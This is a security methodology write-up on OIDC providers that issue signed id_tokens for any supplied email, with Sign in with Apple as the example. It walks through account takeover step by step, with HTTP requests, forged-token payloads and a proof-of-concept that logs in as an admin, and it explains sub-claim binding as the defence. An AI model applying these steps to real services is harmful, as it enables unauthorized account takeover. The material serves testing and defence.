# OIDC Provider Email Claim Not Validated at Issuance

## Overview

Some OIDC providers accept arbitrary email address at token generation time, returning validly signed `id_token` containing that email without verifying requester owns it. Third-party relying parties that trust `email` claim in provider's JWT — without also validating `sub` (subject) claim — are fully vulnerable to account takeover. Vulnerability lives in OIDC provider's token issuance logic, not in relying party's signature verification.

## Indicators of Vulnerability

- OIDC token request body accepts `email` parameter that is reflected verbatim into signed `id_token`
- provider does not require prior session context, PKCE verifier, or bound state for token generation
- relying party performs account lookup using `email` alone, ignoring `sub`
- Multiple relying parties share same OIDC provider integration; single provider flaw impacts all of them
- provider issues `"email_verified": "true"` without verifying ownership

## Exploitation Methodology

### Step 1: Identify token generation endpoint

Intercept OIDC authorization flow using Caido and trace callback where `id_token` is returned. Locate server-side endpoint that issues token (not authorization redirect — actual JWT minting call).

```bash
# Look for Apple-style OIDC token generation in the login flow
curl -s https://target.example.com/login | grep -i "appleid\|apple-auth\|sign.*apple\|oidc\|id_token"

# Apple's relay email pattern (private email proxy):
# XXXXX@privaterelay.appleid.com
```

### Step 2: Request token for arbitrary email address

Send direct POST to token generation endpoint with victim-controlled email in body. No authentication is required in vulnerable configuration.

```http
POST /auth/token/generate HTTP/1.1
Host: idp.target.example.com
Content-Type: application/json

{"email":"victim@example.com"}
```

If endpoint is Apple's Sign In with Apple service specifically, call structure is:

```http
POST /XXXX/XXXX HTTP/1.1
Host: appleid.apple.com
Content-Type: application/json

{"email":"victim@example.com"}
```

### Step 3: Receive validly signed JWT

Provider returns fully signed `id_token` embedding attacker-supplied email:

```json
{
  "authorization": {
    "id_token": "eyJraWQiOiJlWGF1bm1MIiwiYWxnIjoiUlMyNTYifQ.XXXXX.XXXXX",
    "grant_code": "XXX.0.nzr.XXXX",
    "scope": ["name", "email"]
  },
  "authorizedData": {
    "userId": "XXX.XXXXX.XXXX"
  },
  "consentRequired": false
}
```

Decoded payload of forged token:

```json
{
  "iss": "https://appleid.apple.com",       // Legitimate issuer — passes signature check
  "aud": "com.XXXX.weblogin",               // Target application's client ID
  "exp": 158XXXXXXX,
  "iat": 158XXXXXXX,
  "sub": "XXXX.XXXXX.XXXX",                 // Opaque subject — does NOT match victim's real sub
  "email": "victim@example.com",            // Attacker-controlled value signed by provider
  "email_verified": "true",                 // Provider asserts ownership — incorrectly
  "auth_time": 158XXXXXXX,
  "nonce_supported": true
}
```

### Step 4: Submit forged token to relying party

Deliver `id_token` to target application's OIDC callback endpoint:

```http
POST /auth/oidc/callback HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

code=XXX&id_token=eyJraWQiOiJlWGF1bm1MIiwiYWxnIjoiUlMyNTYifQ.XXXXX.XXXXX&state=YYY
```

If application performs account lookup by `email` only, it authenticates attacker as victim.

### Step 5: Test sub-claim validation

Determine whether application validates `sub` as second factor:

```bash
# Test with your own account: forge a token with your email but a wrong sub.
# If login still succeeds → application uses email only → exploitable.
# If login fails → application binds sub → not directly exploitable via this path.
```

## Example Requests and Responses

**Vulnerable application callback (email-only lookup):**

```http
POST /api/v1/auth/social/apple HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "id_token": "<FORGED_JWT_WITH_VICTIM_EMAIL>"
  // id_token passes signature verification against Apple's public keys
  // Application queries its user table: SELECT * FROM users WHERE email = 'victim@example.com'
  // Session issued for that row — account taken over
}
```

**Secure application callback (sub-claim lookup):**

```http
POST /api/v1/auth/social/apple HTTP/1.1
Host: target.example.com
Content-Type: application/json

{
  "id_token": "<FORGED_JWT_WITH_VICTIM_EMAIL>"
  // Application queries: SELECT * FROM users WHERE apple_sub = 'XXXX.XXXXX.XXXX'
  // sub in forged token does not match victim's stored sub → 401 Unauthorized
}
```

## Validation and Impact Demonstration

**CONFIRM:** Create two test accounts. For one account, forge token with other account's email. If login succeeds using forged token, vulnerability is confirmed.

**EXPLOIT:** Obtain any known user's email address (registration page, user directory, public profile). Use it in token generation request to receive signed JWT. Submit to callback endpoint to authenticate as that user.

**POC progression:**
1. Register attacker@test.example.com as legitimate user via normal OIDC flow
2. POST `{"email": "admin@target.example.com"}` to token generation endpoint
3. Receive signed `id_token` with `"email": "admin@target.example.com"`
4. Submit `id_token` to `/api/v1/auth/social/callback`
5. Observe session cookie issued for admin account

## Key Takeaways

- `sub` claim in OIDC `id_token` is stable, provider-assigned identifier for specific user. `email` claim is mutable and must never be used as sole account-matching key — OIDC explicitly requires `sub` for identity binding.
- This attack class exists at provider level; every relying party trusting that provider is simultaneously affected unless they independently validate `sub`.
- Sign in with Apple is canonical example because it is mandatory for iOS apps offering social login, creating exceptionally large blast radius from single provider flaw.
- Testing: always check whether swapping `sub` while keeping `email` constant causes relying party to reject or accept token — that single test determines exploitability.
- Severity: **P1** (authentication bypass / account takeover) when exploitable; exploitability depends on whether relying party enforces `sub` binding.
